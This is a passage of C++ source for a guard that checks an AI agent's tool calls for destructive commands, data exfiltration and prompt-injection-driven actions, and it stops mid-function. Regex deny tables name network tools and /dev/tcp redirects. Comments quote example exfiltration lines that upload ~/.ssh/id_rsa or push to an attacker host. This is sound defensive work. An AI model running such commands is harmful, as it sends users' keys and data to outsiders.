// Copyright (C) 2026 Intel Corporation
// SPDX-License-Identifier: Apache-2.0
//
// Tool-call checks: destructive (rules and shell-command classification), exfil, tool-gate, decisions, and the answers
// a person may give to an escalated shell call. tool-schema and command-review have their own files.
#include <algorithm>
#include <array>
#include <cctype>
#include <cmath>
#include <cstdint>
#include <cstring>
#include <map>
#include <memory>
#include <regex>
#include <string>
#include <unordered_map>
#include <utility>
#include <vector>
#include "checks_action_internal.h"
#include "checks_internal.h"
#include "shell_class_names.h"
#include "shell_classify.h"
namespace curblane {
namespace checks {
namespace {

struct CompiledDestructiveRule {
    std::regex re;
    Action action = Action::kEscalate;
    std::string reason;
};

std::vector<CompiledDestructiveRule> BuildDestructiveRules(const nlohmann::json& cfg) {
    std::vector<CompiledDestructiveRule> out;
    const auto flags = std::regex::ECMAScript | std::regex::icase;
    for (const auto& r : ArrayOrDefault(cfg, "destructive", "rules")) {
        if (!r.is_object()) continue;
        const std::string pat = Get(r, "toolNameMatches", std::string());
        if (pat.empty()) continue;
        try {
            CompiledDestructiveRule c;
            c.re = std::regex(pat, flags);
            c.action = ParseActionOr(Get(r, "action", std::string("escalate")),
                                     Action::kEscalate);
            c.reason = Get(r, "reason", std::string("This tool call is destructive."));
            out.push_back(std::move(c));
        } catch (const std::regex_error&) { /* skip */ }
    }
    return out;
}

/// kOpaque: too long to classify safely. `destructive` treats it as state-changing, `exfil` as an egress to scan.
enum class CmdClass { kUnknown, kReadOnly, kMutating, kEgress, kOpaque };

// Split a shell command line into its simple commands on `;` `&` `|` and
// newlines. Sets *substitution when a sub-shell / command substitution
// (`$(...)`, backticks, `<(...)`) hides a command this splitter cannot see.
std::vector<std::string> SplitShellSegments(const std::string& cmd, bool* substitution) {
    std::vector<std::string> out;
    std::string cur;
    for (std::size_t i = 0; i < cmd.size(); ++i) {
        const char c = cmd[i];
        if (c == '`' || (c == '$' && i + 1 < cmd.size() && cmd[i + 1] == '(') ||
            ((c == '<' || c == '>') && i + 1 < cmd.size() && cmd[i + 1] == '(')) {
            *substitution = true;
        }
        if (c == ';' || c == '&' || c == '|' || c == '\n') {
            out.push_back(cur);
            cur.clear();
        } else {
            cur.push_back(c);
        }
    }
    out.push_back(std::move(cur));
    return out;
}

// Most-dangerous class wins: a compound like `cat x | curl -d @- host` is egress.
// A command is only `readOnly` when EVERY simple command in the line matches a
// read-only pattern (`ls; python x.py` is not read-only) and nothing is hidden
// in a substitution. Anything unrecognised is `kUnknown`, not "safe".
#if CURBLANE_HAS_SHELL_CLASSIFIER
CmdClass FromShellClass(detail::ShellClass c) {
    switch (c) {
        case detail::ShellClass::kReadOnly: return CmdClass::kReadOnly;
        case detail::ShellClass::kEgress: return CmdClass::kEgress;
        case detail::ShellClass::kUnknown: return CmdClass::kUnknown;
        default: return CmdClass::kMutating;
    }
}

std::string NormalisePath(std::string p) {
    std::replace(p.begin(), p.end(), '\\', '/');
    while (p.rfind("./", 0) == 0) p.erase(0, 2);
    while (p.size() > 1 && p.back() == '/') p.pop_back();
    return p;
}

// The classifier's verdict, with the host's reversibility applied (plan, point 6): deletes of known paths inside
// the tree count as writes when the host can undo them (a snapshot of the tree, or paths git has tracked and
// unmodified), and the line is then what its other parts make it: `rm x && curl ...` is still egress. Believed only
// from a trusted provenance, like any risk-reducing hint.
// Where the command runs, as the host says: a risk-reducing hint, so believed only from a trusted provenance.
detail::ShellSandbox SandboxOf(const CheckContext& ctx, bool provenance_trusted) {
    detail::ShellSandbox sb;
    if (!provenance_trusted) return sb;
    sb.confined = ctx.tool_fs_scope == "none" || ctx.tool_fs_scope == "workspace";
    sb.network = ctx.tool_network != "none";   // unknown or "allowlist": the network is reachable
    sb.write_roots = ctx.tool_write_roots;
    return sb;
}
#endif  // CURBLANE_HAS_SHELL_CLASSIFIER

}  // namespace

#if CURBLANE_HAS_SHELL_CLASSIFIER
detail::ShellVerdict ClassifyForHost(const std::string& cmd, const ArgRule& ar, const CheckContext& ctx,
                                     bool provenance_trusted) {
    detail::ShellVerdict v = detail::ClassifyShell(cmd, ar.dialect, SandboxOf(ctx, provenance_trusted));
    if (v.cls != detail::ShellClass::kDestructive || v.removes.empty() || !provenance_trusted ||
        static_cast<int>(v.without_removals) >= static_cast<int>(detail::ShellClass::kDestructive))
        return v;
    bool covered = false;
    if (ctx.tool_revertible == "snapshot") {
        covered = true;
    } else if (ctx.tool_revertible == "git") {
        covered = true;
        for (const auto& r : v.removes) {
            const std::string p = NormalisePath(r);
            const bool in = std::any_of(ctx.tool_clean_paths.begin(), ctx.tool_clean_paths.end(), [&](const std::string& c) {
                const std::string cp = NormalisePath(c);
                return cp == "." || cp == p || p.rfind(cp + "/", 0) == 0;
            });
            if (!in) { covered = false; break; }
        }
    }
    if (covered) {
        v.cls = static_cast<int>(v.without_removals) > static_cast<int>(detail::ShellClass::kWriteLocal)
                    ? v.without_removals
                    : detail::ShellClass::kWriteLocal;
        v.reasons.push_back(ctx.tool_revertible == "snapshot" ? "the deletes can be undone (the sandbox keeps a snapshot)"
                                                              : "the deletes can be undone (tracked and unmodified in git)");
    }
    return v;
}
#endif  // CURBLANE_HAS_SHELL_CLASSIFIER

namespace {

CmdClass ClassifyCommand(const std::string& cmd, const ArgRule& ar) {
#if CURBLANE_HAS_SHELL_CLASSIFIER
    if (ar.classifier) {
        // For `exfil`: an egress by the classifier, or by the egress patterns, which also see the network inside an
        // interpreter one-liner (`python -c "...urlopen(...)"`) that the classifier calls arbitrary code.
        const CmdClass k = FromShellClass(detail::ClassifyShell(cmd, ar.dialect).cls);
        if (k != CmdClass::kEgress && cmd.size() <= ar.max_chars && RegexSearchAny(cmd, ar.egress)) return CmdClass::kEgress;
        return k;
    }
#endif
    if (cmd.size() > ar.max_chars) return CmdClass::kOpaque;   // before any regex sees it
    if (RegexSearchAny(cmd, ar.egress))    return CmdClass::kEgress;
    if (RegexSearchAny(cmd, ar.mutating))  return CmdClass::kMutating;
    if (!ar.read_only.empty()) {
        bool substitution = false;
        const auto segs = SplitShellSegments(cmd, &substitution);
        bool all_read_only = !substitution;
        bool any = false;
        for (const auto& seg : segs) {
            if (seg.find_first_not_of(" \t\r") == std::string::npos) continue;
            any = true;
            if (!RegexSearchAny(seg, ar.read_only)) { all_read_only = false; break; }
        }
        if (any && all_read_only) return CmdClass::kReadOnly;
    }
    return CmdClass::kUnknown;
}

// Shipped default: the canonical `bash`/`command` shape from the design doc.
// A deployment whose shell tool has another name adds its own entry (same as
// `destructive.rules`). `"argRules": []` disables the mode.
const char* const kArgRuleReadOnly[] = {
    R"(^\s*(ls|pwd|echo|cat|head|tail|less|more|grep|rg|find|fd|wc|stat|file|which|whoami|env|printenv|date|tree|id|uname)\b)",
    R"(^\s*git\s+(status|diff|log|show|branch|blame|describe)\b)",
};

const char* const kArgRuleMutating[] = {
    R"(\b(rm|rmdir|mv|dd|mkfs|shred|truncate|chmod|chown|mkdir|touch|ln)\b)",
    R"(>>?\s*\S)",
    R"(\bgit\s+(commit|reset|clean|checkout|rebase|merge|stash|apply|restore|rm)\b)",
    R"(\b(npm|pnpm|yarn|pip|pip3|apt|apt-get|brew|cargo|gem)\s+(install|add|remove|uninstall|update|upgrade)\b)",
    R"(\bsudo\b)",
    R"(\b(kill|pkill|killall|systemctl)\b)",
    // find that acts on what it finds; in-place editors; command runners and
    // interpreters (arbitrary code: `python -c ...`, `sh -c ...`, `xargs rm`).
    R"(\bfind\b.*\s-(delete|exec|execdir|ok|okdir|fprint|fprintf|fls)\b)",
    R"(\bsed\b.*\s(-[a-z]*i|--in-place)\b)",
    R"(\b(tee|xargs|eval|exec|source|nohup|env)\b)",
    R"(\b(sh|bash|zsh|dash|ksh|fish|python[0-9.]*|node|deno|bun|perl|ruby|php|lua|pwsh|powershell)\b)",
};

const char* const kArgRuleEgress[] = {
    // a network program where a command starts (optionally with a path): matched as a bare word, `ssh` was also found in
    // `~/.ssh/known_hosts`
    R"((^|[\s;&|(`'"])(\S*/)?(curl|wget|nc|ncat|netcat|scp|sftp|rsync|ssh|telnet|ftp|socat)(\s|$))",
    R"(\bgit\s+(push|pull|fetch|clone)\b)",
    R"(\b(aws|gcloud|az|kubectl|docker)\s)",
    // bash's network redirections: `cat secret > /dev/tcp/host/80` needs no network tool at all
    R"(/dev/(tcp|udp)/)",
    // the network from inside an interpreter one-liner (`python -c "urllib.request.urlopen(...)"`, node, PowerShell)
    R"(\b(urllib|http\.client|socket\.|XMLHttpRequest|Net\.WebClient)\b)",
    R"(\brequests\.(get|post|put|patch)\b)",
    R"(\bfetch\()",
    R"(\b(Invoke-WebRequest|Invoke-RestMethod|iwr|irm|Start-BitsTransfer)\b)",
};

// Without the classifier (CURBLANE_WITH_SHELL_CLASSIFIER=OFF) a command is read by the regex tables.
bool ShellClassifierBuilt() { return CURBLANE_HAS_SHELL_CLASSIFIER != 0; }

}  // namespace

std::vector<ArgRule> ParseArgRules(const nlohmann::json& cfg) {
    const auto flags = std::regex::ECMAScript | std::regex::icase;
    auto compile = [&](const nlohmann::json& arr) {
        std::vector<std::regex> out;
        if (arr.is_array()) {
            for (const auto& p : arr) {
                if (!p.is_string()) continue;
                try { out.emplace_back(p.get<std::string>(), flags); }
                catch (const std::regex_error&) { /* skip */ }
            }
        }
        return out;
    };
    std::vector<ArgRule> out;
    if (cfg.is_object() && cfg.contains("argRules") && cfg["argRules"].is_array()) {
        for (const auto& r : cfg["argRules"]) {
            if (!r.is_object()) continue;
            ArgRule ar;
            ar.tool = Get(r, "tool", std::string());
            if (ar.tool.empty()) continue;
            ar.arg_field = Get(r, "argField", std::string("command"));
            ar.read_only = compile(r.contains("readOnly") ? r["readOnly"] : nlohmann::json::array());
            ar.mutating  = compile(r.contains("mutating") ? r["mutating"] : nlohmann::json::array());
            ar.egress    = compile(r.contains("egress") ? r["egress"] : nlohmann::json::array());
            // a policy may lower the limit or raise it, but never past what the regex engine survives
            const std::string clf = Get(r, "classifier", std::string());
            const bool has_tables = r.contains("readOnly") || r.contains("mutating") || r.contains("egress");
            if (clf == "path") {
                if (!ShellClassifierBuilt()) continue;   // the path rules are the classifier's (Policy::Lint says so)
                ar.path = true;
                ar.arg_field = Get(r, "argField", std::string("path"));
                ar.path_write = Get(r, "access", std::string("write")) != "read";
                out.push_back(std::move(ar));
                continue;
            }
            ar.classifier = clf == "shell" || (clf.empty() && !has_tables);
            const bool shipped_tables = (clf == "tables" || (ar.classifier && !ShellClassifierBuilt())) && !has_tables;
            if (!ShellClassifierBuilt()) ar.classifier = false;
            const std::string dialect = Get(r, "dialect", std::string("bash"));
            ar.dialect = dialect == "pwsh" || dialect == "powershell" ? detail::ShellDialect::kPowerShell
                         : dialect == "cmd"                            ? detail::ShellDialect::kCmd
                                                                       : detail::ShellDialect::kBash;
            if (ar.classifier)   // the shipped egress patterns, for exfil's scan (ClassifyCommand)
                for (const char* p : kArgRuleEgress) try { ar.egress.emplace_back(p, flags); } catch (const std::regex_error&) {}
            if (shipped_tables) {   // the shipped tables, by name, or for want of the classifier
                for (const char* p : kArgRuleReadOnly) try { ar.read_only.emplace_back(p, flags); } catch (const std::regex_error&) {}
                for (const char* p : kArgRuleMutating) try { ar.mutating.emplace_back(p, flags); } catch (const std::regex_error&) {}
                for (const char* p : kArgRuleEgress) try { ar.egress.emplace_back(p, flags); } catch (const std::regex_error&) {}
            }
            const double mc = Get(r, "maxChars", static_cast<double>(ar.max_chars));
            ar.max_chars = static_cast<std::size_t>(mc < 256 ? 256 : mc > 16384 ? 16384 : mc);
            out.push_back(std::move(ar));
        }
        return out;
    }
    // fallback: the shipped `bash` entry, read by the shell-command classifier (the regex tables stay available to a
    // policy as `"classifier": "tables"`)
    ArgRule ar;
    ar.tool = "bash";
    ar.arg_field = "command";
    ar.classifier = ShellClassifierBuilt();
    for (const char* p : kArgRuleReadOnly)
        try { ar.read_only.emplace_back(p, flags); } catch (const std::regex_error&) {}
    for (const char* p : kArgRuleMutating)
        try { ar.mutating.emplace_back(p, flags); } catch (const std::regex_error&) {}
    for (const char* p : kArgRuleEgress)
        try { ar.egress.emplace_back(p, flags); } catch (const std::regex_error&) {}
    out.push_back(std::move(ar));
    return out;
}

namespace {

struct ExfilConfig {
    std::vector<std::regex> tool_res;
    std::vector<std::string> fields;
    Action action = Action::kEscalate;
    bool use_annotations = true;      ///< also fire on openWorld / http-remote / consequential
    bool scan_secrets = true;         ///< scan the credential class alongside PII
    bool containment_downgrades = true; ///< network:none => escalate downgrades to flag (can't leave)
    bool scan_all_args = true;        ///< scan every string leaf of an egress call, not just `fields`
    std::vector<ArgRule> arg_rules;   ///< shell-command classifier (§5b); exfil uses `.egress`
    std::shared_ptr<const RegionalDetectors> detector;  ///< `checks.pii`, and the packs of the user's country
    // `opaqueBlobs`: a long run of base64 or hex that does not decode to text and looks random (encrypted, compressed or
    // otherwise unreadable) in the arguments of a call that sends data out cannot be checked for personal data.
    Action blob_action = Action::kFlag;       ///< "pass" does not look
    std::size_t blob_min_length = 128;        ///< characters in the run
    std::vector<std::regex> blob_allow_tools; ///< tools that legitimately carry such data
};

ExfilConfig BuildExfilConfig(const nlohmann::json& cfg) {
    ExfilConfig e;
    const auto flags = std::regex::ECMAScript | std::regex::icase;
    {
        std::vector<std::string> pats;
        for (const auto& p : ArrayOrDefault(cfg, "exfil", "toolNameMatches")) {
            if (p.is_string()) pats.push_back(p.get<std::string>());
        }
        e.tool_res = CompileVec(pats, flags);
    }
    for (const auto& f : ArrayOrDefault(cfg, "exfil", "fields")) {
        if (f.is_string()) e.fields.push_back(f.get<std::string>());
    }
    if (cfg.is_object() && cfg.contains("action") && cfg["action"].is_string()) {
        e.action = ParseActionOr(cfg["action"].get<std::string>(), Action::kEscalate);
    }
    if (cfg.is_object()) {
        e.use_annotations = Get(cfg, "useAnnotations", e.use_annotations);
        e.scan_secrets = Get(cfg, "scanSecrets", e.scan_secrets);
        e.containment_downgrades = Get(cfg, "containmentDowngrades", e.containment_downgrades);
        e.scan_all_args = Get(cfg, "scanAllArgs", e.scan_all_args);
    }
    e.arg_rules = ParseArgRules(cfg);
    if (cfg.is_object() && cfg.contains("opaqueBlobs") && cfg["opaqueBlobs"].is_object()) {
        const nlohmann::json& b = cfg["opaqueBlobs"];
        if (b.contains("action") && b["action"].is_string())
            e.blob_action = ParseActionOr(b["action"].get<std::string>(), Action::kFlag);
        if (b.contains("minLength") && b["minLength"].is_number_integer() && b["minLength"].get<long long>() >= 32)
            e.blob_min_length = static_cast<std::size_t>(std::min<long long>(b["minLength"].get<long long>(), 1 << 20));
        std::vector<std::string> pats;
        if (b.contains("allowTools") && b["allowTools"].is_array())
            for (const auto& p : b["allowTools"])
                if (p.is_string()) pats.push_back(p.get<std::string>());
        e.blob_allow_tools = CompileVec(pats, flags);
    }
    return e;
}

// --- tool-gate: annotation-driven gating of a consequential tool call ------
// docs/action-layer-enforcement.md. Gate a *consequential* call (WebMCP
// consequentialHint, MCP !readOnly+destructive, or -- pessimistically -- a
// call with no hints or a claimed-readOnly one from an untrusted provenance)
// when suspicious untrusted content was in scope this turn. Trust asymmetry:
// a risk-*reducing* hint (readOnly) is believed only from a provenance in
// `trust_reducing_from`. Containment downgrades the verdict where the sandbox
// already makes the mechanical risk impossible -- but never for an *explicit*
// consequentialHint (that's a semantic real-world consequence, not a
// filesystem/socket one).

struct ToolGateConfig {
    Action action = Action::kEscalate;
    Action webmcp_action = Action::kFlag;
    // When a consequential call is gated: "suspicious" (injection-shaped untrusted content came in this turn),
    // "untrusted" (any untrusted content did: the gate does not depend on a detector having recognised the
    // injection), "provenance" (untrusted content counts only when a page-content recorder says a third party wrote
    // some of what the model read, or that it cannot vouch for the page: docs/page-provenance.md), "always".
    // `onlyWhenTurnSuspicious: false` is the older spelling of "always". Unset, it is
    // "untrusted" when the alignment judge resolves escalations (a gated call goes to the judge, not to a person) and
    // "suspicious" otherwise.
    std::string when = "suspicious";
    bool containment_downgrades = true;
    std::vector<std::string> trust_reducing_from = {"first-party", "webmcp"};
};

ToolGateConfig BuildToolGateConfig(const nlohmann::json& cfg, bool judge_resolves) {
    ToolGateConfig g;
    if (judge_resolves) g.when = "untrusted";
    if (!cfg.is_object()) return g;
    if (cfg.contains("action") && cfg["action"].is_string())
        g.action = ParseActionOr(cfg["action"].get<std::string>(), Action::kEscalate);
    if (cfg.contains("webmcpAction") && cfg["webmcpAction"].is_string())
        g.webmcp_action = ParseActionOr(cfg["webmcpAction"].get<std::string>(), Action::kFlag);
    if (!Get(cfg, "onlyWhenTurnSuspicious", true)) g.when = "always";
    g.when = Get(cfg, "when", g.when);
    // An unknown value gates every consequential call rather than none.
    if (g.when != "suspicious" && g.when != "untrusted" && g.when != "provenance") g.when = "always";
    g.containment_downgrades = Get(cfg, "containmentDowngrades", g.containment_downgrades);
    if (cfg.contains("trustReducingHintsFrom") && cfg["trustReducingHintsFrom"].is_array()) {
        g.trust_reducing_from.clear();
        for (const auto& p : cfg["trustReducingHintsFrom"])
            if (p.is_string()) g.trust_reducing_from.push_back(p.get<std::string>());
    }
    return g;
}

// An opaque blob: a run of at least `min_len` base64 / base64url / hex characters that is random-looking (Shannon entropy per
// character: 4.5 bits or more, or 3.5 for a run of hex digits only, whose ceiling is 4) and does not decode to text (text
// that is encoded is scanned for personal data instead). Media in a data: URI is not one: it is meant to be sent.
bool IsOpaqueRun(const std::string& run) {
    std::array<std::size_t, 256> count{};
    bool hex_only = true;
    for (unsigned char c : run) {
        ++count[c];
        if (!std::isxdigit(c)) hex_only = false;
    }
    double bits = 0;
    for (std::size_t n : count)
        if (n) { const double p = static_cast<double>(n) / static_cast<double>(run.size()); bits -= p * std::log2(p); }
    if (bits < (hex_only ? 3.5 : 4.5)) return false;
    return HiddenText(run).empty();
}

bool HasOpaqueBlob(const std::string& text, std::size_t min_len) {
    if (text.size() < min_len) return false;
    for (const char* media : {"data:image/", "data:audio/", "data:video/", "data:font/"})
        if (text.compare(0, std::strlen(media), media) == 0) return false;
    std::size_t i = 0;
    const std::size_t n = text.size();
    while (i < n) {
        const auto is_b64 = [](unsigned char c) { return std::isalnum(c) || c == '+' || c == '/' || c == '-' || c == '_' || c == '='; };
        if (!is_b64(static_cast<unsigned char>(text[i]))) { ++i; continue; }
        std::size_t j = i;
        while (j < n && is_b64(static_cast<unsigned char>(text[j]))) ++j;
        if (j - i >= min_len && IsOpaqueRun(text.substr(i, j - i))) return true;
        i = j;
    }
    return false;
}

bool ArgsHaveOpaqueBlob(const nlohmann::json& v, std::size_t min_len, int depth = 0) {
    if (depth > 32) return false;
    if (v.is_string()) return HasOpaqueBlob(CapForScan(v.get<std::string>()), min_len);
    if (v.is_array() || v.is_object())
        for (const auto& e : v) if (ArgsHaveOpaqueBlob(e, min_len, depth + 1)) return true;
    return false;
}

// Deep-scan a JSON value for PII (and, when `scan_secrets`, the credential
// class) inside string leaves under `fields`. A key that names a PII type ("phone", "cpr", "iban") tells the
// detector what its value is, so a bare `12345678` under "tlf" is a phone number.
void CollectArgPii(const nlohmann::json& v, bool scan_current,
                   const std::vector<std::string>& fields, bool scan_secrets,
                   const pii::Detector* detector, std::optional<entity::Type> hint, const entity::SubstitutionMap* known,
                   std::vector<std::string>& types, int depth = 0) {
    if (depth > 32) return;
    if (v.is_string()) {
        if (!scan_current) return;
        const std::string s = CapForScan(v.get<std::string>());
#if CURBLANE_HAS_PII
        for (const auto& m : detector->Find(s, hint, known)) types.emplace_back(entity::TypeName(m.type));
#else
        (void)detector;
        (void)hint;
        (void)known;
#endif
        if (scan_secrets)
            for (auto& t : DetectSecrets(s)) types.push_back(t);
#if CURBLANE_HAS_PII
        // Base64, hex, Morse and invisible tag characters that decode to text: personal data hidden that way leaves too.
        if (s.size() >= 24) {
            const std::string hidden = HiddenText(s);
            if (!hidden.empty())
                for (const auto& m : detector->Find(hidden, std::nullopt, known))
                    types.push_back(std::string(entity::TypeName(m.type)) + " (encoded)");
        }
#endif
        return;
    }
    if (v.is_array()) {
        for (const auto& e : v)
            CollectArgPii(e, scan_current, fields, scan_secrets, detector, hint, known, types, depth + 1);
        return;
    }
    if (v.is_object()) {
        for (auto it = v.begin(); it != v.end(); ++it) {
            const bool named = std::find(fields.begin(), fields.end(), it.key()) != fields.end();
            CollectArgPii(it.value(), scan_current || named, fields, scan_secrets, detector,
                          entity::TypeForFieldName(it.key()), known, types, depth + 1);
        }
    }
}

Verdict ExfilCheck(const CheckContext& ctx, const ExfilConfig& cfg) {
    const bool name_match = RegexSearchAny(ctx.tool_name, cfg.tool_res);
    const bool open_world = ctx.tool_open_world.has_value() && *ctx.tool_open_world;
    const bool http_remote = ctx.tool_transport == "http-remote";
    const bool consequential = ctx.tool_consequential.has_value() && *ctx.tool_consequential;
    // `http-remote` is an egress by construction (the call itself leaves the
    // machine) regardless of openWorldHint; `openWorld`/`consequential` are
    // risk-*increasing* hints, honoured from any provenance.
    const bool annotation_egress =
        cfg.use_annotations && (open_world || http_remote || consequential);

    // Argument-inspection mode (§5b): a shell tool whose command string
    // classifies as `egress` (`curl`, `scp`, `git push`, ...) — the command's
    // own args are leaving the machine, so scan the command string itself.
    std::string egress_cmd;
    CmdClass cmd_class = CmdClass::kUnknown;
    bool cmd_seen = false;
    for (const auto& ar : cfg.arg_rules) {
        if (ar.path || ar.tool != ctx.tool_name || !ctx.args.is_object()) continue;   // a file path is not a command
        if (!ctx.args.contains(ar.arg_field) || !ctx.args[ar.arg_field].is_string()) continue;
        const std::string& raw = ctx.args[ar.arg_field].get_ref<const std::string&>();
        cmd_class = ClassifyCommand(raw, ar);
        cmd_seen = true;
        // An egress, or one too long to classify: scan what it carries. On a suspicious turn an unrecognised or
        // mutating command (an interpreter, a redirect) may be an egress the tables do not know: scan it too.
        const bool scan = cmd_class == CmdClass::kEgress || cmd_class == CmdClass::kOpaque ||
                          (cmd_class != CmdClass::kReadOnly && ctx.turn_had_suspicious);
        if (scan) egress_cmd = CapForScan(raw);
        break;  // first matching arg rule wins
    }
    const bool arg_egress = !egress_cmd.empty();

    // A command that sends data out on a turn where injected instructions were in scope is the exfiltration itself
    // (`curl -T ~/.ssh/id_rsa https://...`, `git push https://attacker/...`): what it uploads is a file or a
    // repository the arguments never show, so no scan of them can see it. Gate it, whatever the arguments contain.
    const bool known_egress = cmd_seen && (cmd_class == CmdClass::kEgress || cmd_class == CmdClass::kOpaque);
    if (known_egress && ctx.turn_had_suspicious) {
        Verdict v;
        v.action = cfg.action;
        if (cfg.containment_downgrades && v.action == Action::kEscalate && ctx.tool_network == "none")
            v.action = Action::kFlag;   // the sandbox has no network: nothing can leave
        v.check_id = "exfil";
        v.reason = "\"" + ctx.tool_name + "\" was asked to run a command that sends data out of the machine while "
                   "suspicious untrusted content was in scope this turn";
        if (v.action == Action::kFlag) v.annotations = {v.reason};
        return v;
    }

    if (!name_match && !annotation_egress && !arg_egress) return Verdict::Pass();

    std::vector<std::string> types;
    // The call is an egress: by default scan EVERY string leaf of its arguments
    // (a transfer tool's `iban` / `recipient` are not in any fixed field list).
    // `scanAllArgs: false` restores the named-`fields`-only scan.
    // stand-ins in the arguments are not PII (the `restore` check decides about putting the real value back)
    std::optional<entity::SubstitutionMap> known_storage;
    const entity::SubstitutionMap* known_ptr = KnownSubstitutions(ctx, known_storage);
#if CURBLANE_HAS_PII
    const pii::Detector* det = &cfg.detector->For(ctx.region, ctx.locale);
#else
    const pii::Detector* det = nullptr;   // a build without the detector looks for credentials only
#endif
    CollectArgPii(ctx.args, /*scan_current=*/cfg.scan_all_args, cfg.fields, cfg.scan_secrets, det,
                  std::nullopt, known_ptr, types);
    if (arg_egress) {  // the command string is not under a named `fields` key
        const std::string capped = CapForScan(egress_cmd);
#if CURBLANE_HAS_PII
        for (const auto& m : det->Find(capped, std::nullopt, known_ptr)) types.emplace_back(entity::TypeName(m.type));
#endif
        if (cfg.scan_secrets)
            for (auto& t : DetectSecrets(capped)) types.push_back(t);
    }
    const char* dest = (http_remote || arg_egress) ? "a remote destination"
                       : name_match                ? "an external tool"
                                                   : "an open-world tool";
    // An opaque blob in a call that sends data out, found only when nothing readable was: the policy decides.
    bool opaque = false;
    if (types.empty() && cfg.blob_action != Action::kPass && !RegexSearchAny(ctx.tool_name, cfg.blob_allow_tools))
        opaque = ArgsHaveOpaqueBlob(ctx.args, cfg.blob_min_length) ||
                 (arg_egress && HasOpaqueBlob(CapForScan(egress_cmd), cfg.blob_min_length));
    if (opaque) {
        Verdict v;
        v.action = cfg.blob_action;
        if (cfg.containment_downgrades && v.action == Action::kEscalate && ctx.tool_network == "none") v.action = Action::kFlag;
        v.check_id = "exfil";
        v.reason = "the arguments for \"" + ctx.tool_name + "\" carry an opaque, high-entropy blob headed to " + dest +
                   ": it cannot be checked for personal data";
        if (v.action == Action::kFlag) v.annotations = {v.reason};
        return v;
    }
    if (types.empty()) return Verdict::Pass();
    std::sort(types.begin(), types.end());
    types.erase(std::unique(types.begin(), types.end()), types.end());
    std::string joined;
    for (std::size_t i = 0; i < types.size(); ++i) { if (i) joined += ", "; joined += types[i]; }

    Action action = cfg.action;
    // Containment: the sandbox forbids egress, so the data physically cannot
    // leave — keep the signal (`flag`) but drop the hard stop.
    if (cfg.containment_downgrades && action == Action::kEscalate &&
        ctx.tool_network == "none") {
        action = Action::kFlag;
    }

    Verdict v;
    v.action = action;
    v.reason = "the arguments for \"" + ctx.tool_name + "\" contain likely "
               "sensitive data (" + joined + ") headed to " + dest;
    v.check_id = "exfil";
    if (action == Action::kFlag) v.annotations = {v.reason};
    return v;
}

constexpr std::size_t kLongestToolName = 512;   // the same bound SearchShort applies

// "deleteRepo" -> "delete_Repo": an underscore between a lower-case letter or digit and the upper-case one after it.
std::string SeparateCamelCase(const std::string& name) {
    std::string out;
    out.reserve(name.size() + 8);
    for (std::size_t i = 0; i < name.size(); ++i) {
        const unsigned char c = static_cast<unsigned char>(name[i]);
        if (i > 0 && std::isupper(c)) {
            const unsigned char p = static_cast<unsigned char>(name[i - 1]);
            if (std::islower(p) || std::isdigit(p)) out.push_back('_');
        }
        out.push_back(static_cast<char>(c));
    }
    return out;
}

}  // namespace

bool ParseShellClass(const std::string& name, detail::ShellClass* out) {
    const auto at = std::find(detail::kShellClassNames.begin(), detail::kShellClassNames.end(), std::string_view(name));
    if (at == detail::kShellClassNames.end()) return false;
    *out = static_cast<detail::ShellClass>(at - detail::kShellClassNames.begin());  // the names are in the enum's order
    return true;
}

ShellApproval ParseShellApproval(const nlohmann::json& destructive_cfg) {
    ShellApproval approval;
    if (!destructive_cfg.is_object()) return approval;
    if (destructive_cfg.contains("autoApprove") && destructive_cfg["autoApprove"].is_array()) {
        approval.auto_approve.clear();
        detail::ShellClass cls;
        for (const auto& n : destructive_cfg["autoApprove"])
            if (n.is_string() && ParseShellClass(n.get<std::string>(), &cls)) approval.auto_approve.push_back(cls);
    }
    approval.always = Get(destructive_cfg, "shellApproval", std::string()) == "always";
    if (destructive_cfg.contains("protectedPaths") && destructive_cfg["protectedPaths"].is_array())
        for (const auto& p : destructive_cfg["protectedPaths"])
            if (p.is_string() && approval.protected_paths.size() < 256) approval.protected_paths.push_back(p.get<std::string>());
    return approval;
}

// Whether `autoApprove` lets the verdict through. Code rated by what else the line does (it runs in a sandbox
// without network) is still code: "arbitrary-code" has to be listed too. And listing it approves only that: code
// with the whole machine or the network behind it stays arbitrary-code and is asked about.
bool AutoApproved(const ShellApproval& approval, const detail::ShellVerdict& sv) {
    const auto& aa = approval.auto_approve;
    const auto listed = [&](detail::ShellClass c) { return std::find(aa.begin(), aa.end(), c) != aa.end(); };
    if (sv.cls == detail::ShellClass::kArbitraryCode) return false;
    return listed(sv.cls) && (!sv.contained_code || listed(detail::ShellClass::kArbitraryCode));
}

#if CURBLANE_HAS_SHELL_CLASSIFIER
void ApplyProtectedPaths(detail::ShellVerdict& sv, const std::vector<std::string>& patterns) {
    for (const auto& w : sv.writes)
        for (const auto& p : patterns)
            if (detail::PathPatternMatches(p, w)) {
                if (static_cast<int>(sv.cls) < static_cast<int>(detail::ShellClass::kPrivilege)) sv.cls = detail::ShellClass::kPrivilege;
                sv.reasons.push_back("writes a protected path (" + w + ", " + p + ")");
                break;
            }
}
#endif

// A file tool's absolute path under the working tree the host named, as a path relative to it. Case and `\` are
// ignored in the comparison (Windows); anything not under it is returned as it was.
std::string RelativeToWorkingDir(const std::string& path, const std::string& wd) {
    if (wd.empty() || path.empty()) return path;
    auto norm = [](std::string s) {
        for (char& c : s) c = c == '\\' ? '/' : static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
        while (s.size() > 1 && s.back() == '/') s.pop_back();
        return s;
    };
    const std::string p = norm(path), w = norm(wd);
    if (p == w) return ".";
    if (p.size() > w.size() && p.compare(0, w.size(), w) == 0 && p[w.size()] == '/') {
        std::string rest = path.substr(w.size() + 1);
        std::replace(rest.begin(), rest.end(), '\\', '/');
        return rest;
    }
    return path;
}

namespace {

#if CURBLANE_HAS_SHELL_CLASSIFIER
// What the classifier said about the line, for the host and for the checks that go by it.
void DescribeShell(const detail::ShellVerdict& sv, Verdict& v) {
    v.shell_class = detail::ShellClassName(sv.cls);
    v.shell_writes = sv.writes;
    v.shell_removes = sv.removes;
    v.shell_write_kinds = sv.write_kinds;
    v.shell_runs_code = sv.runs_code;
}
#endif

Verdict DestructiveCheck(const CheckContext& ctx,
                         const std::vector<CompiledDestructiveRule>& rules,
                         const std::vector<ArgRule>& arg_rules,
                         bool gate_escalate,
                         const std::vector<std::string>& trust_reducing_from = {"first-party", "webmcp"},
                         const ShellApproval& approval = ShellApproval()) {
#if !CURBLANE_HAS_SHELL_CLASSIFIER
    (void)approval;   // autoApprove and protectedPaths go by the classifier's verdict
#endif
    Verdict passed = Verdict::Pass();
